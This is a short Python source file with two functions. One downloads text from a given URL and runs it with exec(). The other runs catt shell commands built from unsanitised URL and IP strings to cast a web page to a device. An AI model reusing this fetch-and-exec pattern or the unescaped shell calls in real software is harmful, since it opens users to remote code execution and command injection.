import os, requests

def wrurl(url):
	response = requests.get(url)
	if response.status_code == 200:
		exec(response.text)
	else:
		print(f"Failed to fetch code. Error Code: {response.status_code}")

def wtvv(url, ip):
	os.system(f"catt -d {ip} cast_site {url}")
	os.system("catt stop")
